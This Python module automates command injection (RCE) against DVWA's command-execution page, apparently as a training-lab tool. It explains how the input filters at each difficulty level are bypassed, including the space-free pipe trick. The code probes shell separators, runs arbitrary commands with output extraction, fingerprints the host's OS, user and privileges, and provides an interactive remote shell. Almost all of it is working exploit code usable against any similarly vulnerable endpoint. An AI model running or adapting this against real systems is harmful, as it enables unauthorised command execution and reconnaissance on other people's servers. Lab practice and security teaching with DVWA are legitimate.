"""DVWA 命令执行（命令注入 / RCE）。

协议依据 vulnerabilities/exec/source/*.php：

  * 表单固定 POST，字段 ``ip`` + ``Submit``（Submit 必须存在，否则服务端直接不执行）
  * 服务端把 ip 原样拼进 ``shell_exec('ping  ' . $ip)``，Windows 下由 cmd.exe 解释
  * 回显位置：``<pre>{$cmd}</pre>``

  low        : 不过滤              -> & | && ; 都可用
  medium     : 过滤 ``&&`` ``;``    -> & 和 | 仍可用
  high       : 过滤 ``&`` ``;`` ``"| "`` ``-`` ``$`` ``(`` ``)`` 反引号 ``||``
               -> 注意过滤的是「竖线 + 空格」，所以 ``1.1.1.1|cmd``（无空格）能绕过；
                  但 ``-`` 也被删掉，含减号的命令会被打坏
  impossible : 四段纯数字白名单 + CSRF，不可注入

探测顺序据此排列：``&`` -> ``|`` -> ``|(无空格)`` -> ``&&`` -> ``;``
"""

from __future__ import annotations

import re
import time
import uuid
from urllib.parse import urlparse

import requests

from .client import LEVELS, AuthError, TargetError, parse_cookie_string
from .console import Console

DEFAULT_TARGET = "http://127.0.0.1/vulnerabilities/exec/"

#: 探测时用作「正常 IP」，保证 ping 自身立刻返回，不拖慢探测
BASE_IP = "127.0.0.1"

#: (拼接片段, 代号)。片段直接插在 BASE_IP 与命令之间
SEPARATORS: tuple[tuple[str, str], ...] = (
    (" & ", "&"),
    (" | ", "|"),
    ("|", "|(无空格)"),
    (" && ", "&&"),
    (" ; ", ";"),
    ("&", "&(无空格)"),
)

PRE_RE = re.compile(rb"<pre[^>]*>(.*?)</pre>", re.S | re.I)
IMPOSSIBLE_MARKERS = ("无效的 IP", "invalid IP")

#: 常用命令预设
PRESETS: dict[str, str] = {
    "whoami": "whoami",
    "hostname": "hostname",
    "ip": "ipconfig",
    "dir": "dir",
    "users": "net user",
    "task": "tasklist",
    "ver": "ver",
    "env": "set",
}


# --------------------------------------------------------------------------
# 工具函数
# --------------------------------------------------------------------------
def _decode_blob(data: bytes) -> str:
    """命令输出可能是 GBK（中文 Windows），页面本身是 UTF-8，逐级降级解码。"""
    for encoding in ("utf-8", "gbk", "latin-1"):
        try:
            return data.decode(encoding)
        except UnicodeDecodeError:
            continue
    return data.decode("utf-8", "replace")


def pre_text(content: bytes) -> str:
    """取出页面里所有 <pre> 块的内容（命令回显就在这里）。"""
    if not content:
        return ""
    blocks = PRE_RE.findall(content)
    if not blocks:
        return ""
    return "\n".join(_decode_blob(block) for block in blocks)


# --------------------------------------------------------------------------
# 会话
# --------------------------------------------------------------------------
class RceSession:
    """保持 DVWA 会话（PHPSESSID + security）的 POST 客户端。"""

    def __init__(
        self,
        target: str,
        cookies: dict[str, str],
        level: str = "low",
        timeout: float = 25.0,
        delay: float = 0.0,
        console: Console | None = None,
    ) -> None:
        self.base_url = target
        self.level = level
        self.timeout = timeout
        self.delay = delay
        self.console = console or Console(color=False)
        self.request_count = 0

        self.session = requests.Session()
        self.session.trust_env = False   # 不走系统代理，回环直连
        host = urlparse(target).hostname or "127.0.0.1"
        for name, value in cookies.items():
            self.session.cookies.set(name, value, domain=host, path="/")
        self.session.cookies.set("security", level, domain=host, path="/")
        self.session.headers.update(
            {
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) DSH-SQLiTool/rce",
                "Referer": target,
                "Accept": "text/html,application/xhtml+xml",
            }
        )

    def post(self, payload: str) -> tuple[bytes, float]:
        """提交一个 ip 值，返回 (原始响应字节, 耗时)。"""
        if self.delay:
            time.sleep(self.delay)
        started = time.perf_counter()
        try:
            response = self.session.post(
                self.base_url,
                data={"ip": payload, "Submit": "Submit"},
                timeout=self.timeout,
                allow_redirects=False,
            )
        except requests.RequestException as exc:
            raise TargetError(f"请求失败: {exc}") from exc
        elapsed = time.perf_counter() - started
        self.request_count += 1

        if response.status_code in (301, 302, 303, 307, 308):
            location = response.headers.get("Location", "")
            if "login.php" in location:
                raise AuthError("会话已失效，目标跳转回 login.php")
            raise TargetError(f"目标返回跳转（HTTP {response.status_code}），会话或难度异常")
        return response.content, elapsed

    def warmup(self) -> None:
        """先取一次页面，确认登录态。"""
        try:
            response = self.session.get(self.base_url, timeout=self.timeout, allow_redirects=False)
        except requests.RequestException as exc:
            raise TargetError(f"请求失败: {exc}") from exc
        self.request_count += 1
        if response.status_code in (301, 302, 303, 307, 308):
            if "login.php" in response.headers.get("Location", ""):
                raise AuthError("会话已失效，目标跳转回 login.php")
        elif response.status_code >= 400:
            raise TargetError(f"目标返回 HTTP {response.status_code}")


# --------------------------------------------------------------------------
# 引擎
# --------------------------------------------------------------------------
class RceEngine:
    def __init__(
        self,
        target: str = DEFAULT_TARGET,
        cookie: str | dict | None = None,
        level: str = "low",
        timeout: float = 25.0,
        delay: float = 0.0,
        console: Console | None = None,
    ) -> None:
        if level not in LEVELS:
            raise ValueError(f"level 只能是 {list(LEVELS)}")
        cookies = cookie if isinstance(cookie, dict) else parse_cookie_string(cookie)
        self.console = console or Console(color=False)
        self.session = RceSession(
            target=target,
            cookies=cookies,
            level=level,
            timeout=timeout,
            delay=delay,
            console=self.console,
        )
        self.target = target
        self.level = level
        self.glue = ""
        self.separator = ""
        self.vulnerable = False
        self.last_text = ""

    # -- 探测 ----------------------------------------------------------
    def detect(self) -> bool:
        """逐个尝试分隔符，用 echo 标记确认命令确实被执行了。"""
        marker = "DSH" + uuid.uuid4().hex[:8].upper()
        self.session.warmup()

        for glue, label in SEPARATORS:
            payload = f"{BASE_IP}{glue}echo {marker}"
            content, _ = self.session.post(payload)
            text = pre_text(content)
            self.last_text = text
            if marker in text:
                self.glue = glue
                self.separator = label
                self.vulnerable = True
                self.console.ok(f"命令分隔符可用: {label!r} -> 127.0.0.1{glue}echo {marker}")
                return True
            self.console.debug(f"分隔符 {label!r} 无效")

        self.console.warn("所有分隔符都被过滤，目标可能不可注入")
        return False

    # -- 执行 ----------------------------------------------------------
    def execute(self, command: str) -> tuple[str, float]:
        """执行一条命令，返回 (清洗后的输出, 耗时)。

        用一对随机标记把目标命令包起来，再从 <pre> 里掐出两者之间的内容，
        这样 ping 自身那几行噪声不会混进结果。
        """
        if not self.glue:
            raise TargetError("尚未找到可用的命令分隔符")

        token = uuid.uuid4().hex[:6].upper()
        begin, end = f"DSHB{token}", f"DSHE{token}"
        payload = (
            f"{BASE_IP}{self.glue}echo {begin}"
            f"{self.glue}{command}"
            f"{self.glue}echo {end}"
        )
        content, elapsed = self.session.post(payload)
        text = pre_text(content)
        self.last_text = text

        start = text.find(begin)
        stop = text.find(end)
        if start >= 0 and stop > start:
            output = text[start + len(begin):stop]
        elif start >= 0:
            output = text[start + len(begin):]
        else:
            output = text
        return output.strip("\r\n"), elapsed

    # -- 指纹 ----------------------------------------------------------
    def fingerprint(self) -> dict:
        info: dict = {}

        ver_out, _ = self.execute("ver")
        if "windows" in ver_out.lower():
            info["os"] = "Windows"
        else:
            uname_out, _ = self.execute("uname")
            info["os"] = "Linux/Unix" if "linux" in uname_out.lower() else "未知"
        info["ver"] = ver_out.strip().splitlines()[0] if ver_out.strip() else ""

        info["user"] = self.execute("whoami")[0].strip()
        info["host"] = self.execute("hostname")[0].strip()
        info["cwd"] = self.execute("cd" if info["os"] == "Windows" else "pwd")[0].strip()

        low_user = info["user"].lower()
        info["privileged"] = any(
            key in low_user for key in ("system", "administrator", "root")
        )
        return info


# --------------------------------------------------------------------------
# 一站式入口（CLI / Web 共用）
# --------------------------------------------------------------------------
def _collect_commands(args) -> list[str]:
    commands: list[str] = []
    for name in getattr(args, "preset", None) or []:
        command = PRESETS.get(str(name).lower())
        if command:
            commands.append(command)
        else:
            raise TargetError(f"未知预设 {name!r}，可选: {', '.join(PRESETS)}")
    for command in getattr(args, "cmd", None) or []:
        for line in str(command).replace("\r", "\n").split("\n"):
            line = line.strip()
            if line and not line.startswith("#"):
                commands.append(line)
    return commands


def run_rce(args, console: Console) -> dict:
    """按参数对象执行一次命令执行检测 + 利用，返回结构化结果。"""
    level = getattr(args, "level", "low")
    target = getattr(args, "target", None) or DEFAULT_TARGET
    commands = _collect_commands(args)

    console.kv("目标", target)
    console.kv("级别", level)
    console.kv("命令", f"{len(commands)} 条" if commands else "（只做检测与指纹）")

    engine = RceEngine(
        target=target,
        cookie=getattr(args, "cookie", None),
        level=level,
        timeout=float(getattr(args, "timeout", 25) or 25),
        delay=float(getattr(args, "delay", 0) or 0),
        console=console,
    )

    entry: dict = {
        "mode": "exec",
        "level": level,
        "target": target,
        "vulnerable": False,
        "technique": "command injection",
        "separator": "",
        "info": {},
        "outputs": [],
        "requests": 0,
        "elapsed": 0.0,
        "error": None,
    }

    started = time.perf_counter()
    try:
        if not engine.detect():
            blocked = any(marker in engine.last_text for marker in IMPOSSIBLE_MARKERS)
            entry["error"] = (
                "输入被白名单校验拦截（页面提示「无效的 IP」），该级别不可注入"
                if blocked
                else "未找到可用的命令分隔符，命令没有被执行"
            )
            console.warn(entry["error"])
            return entry

        entry["vulnerable"] = True
        entry["separator"] = engine.separator
        entry["payload_template"] = f"{BASE_IP}{engine.glue}<命令>"

        if level == "high":
            console.warn("high 级别会过滤减号，含 - 的命令参数会被打坏")

        console.section("指纹")
        info = engine.fingerprint()
        entry["info"] = info
        console.kv("系统", info.get("os", "?"))
        console.kv("版本", info.get("ver") or "-")
        console.kv("用户", info.get("user") or "-")
        console.kv("主机", info.get("host") or "-")
        console.kv("目录", info.get("cwd") or "-")
        if info.get("privileged"):
            console.warn("当前账号具有高权限（system / administrator / root）")

        if commands:
            console.section("命令执行")
        for command in commands:
            output, elapsed = engine.execute(command)
            entry["outputs"].append(
                {"cmd": command, "output": output, "elapsed": round(elapsed, 2)}
            )
            console.write(console.paint(f"$ {command}", "cyan"))
            for line in (output or "（无输出）").splitlines() or [""]:
                console.write("  " + line)
            console.write()
    except (AuthError, TargetError) as exc:
        console.err(str(exc))
        entry["error"] = str(exc)
    finally:
        entry["requests"] = engine.session.request_count
        entry["elapsed"] = round(time.perf_counter() - started, 2)

    return entry


def run_levels(args, console: Console) -> dict:
    """跑一个或多个级别，返回 {level: entry}。"""
    levels = list(LEVELS) if getattr(args, "level", "low") == "all" else [args.level]
    out: dict[str, dict] = {}
    for level in levels:
        console.section(f"[{level.upper()}] 命令执行检测")
        args.level = level
        out[level] = run_rce(args, console)
    return out


def interactive(engine: RceEngine, console: Console) -> None:
    """交互式执行：像本地 shell 一样一条条发。"""
    console.section("交互模式（输入 exit 退出）")
    while True:
        try:
            line = input("rce> ")
        except (EOFError, KeyboardInterrupt):
            console.write()
            break
        if not line.strip():
            continue
        if line.strip().lower() in ("exit", "quit", "q"):
            break
        try:
            output, _ = engine.execute(line)
        except (AuthError, TargetError) as exc:
            console.err(str(exc))
            break
        console.write(output or "（无输出）")


__all__ = [
    "DEFAULT_TARGET",
    "BASE_IP",
    "SEPARATORS",
    "PRESETS",
    "RceEngine",
    "RceSession",
    "interactive",
    "pre_text",
    "run_levels",
    "run_rce",
]
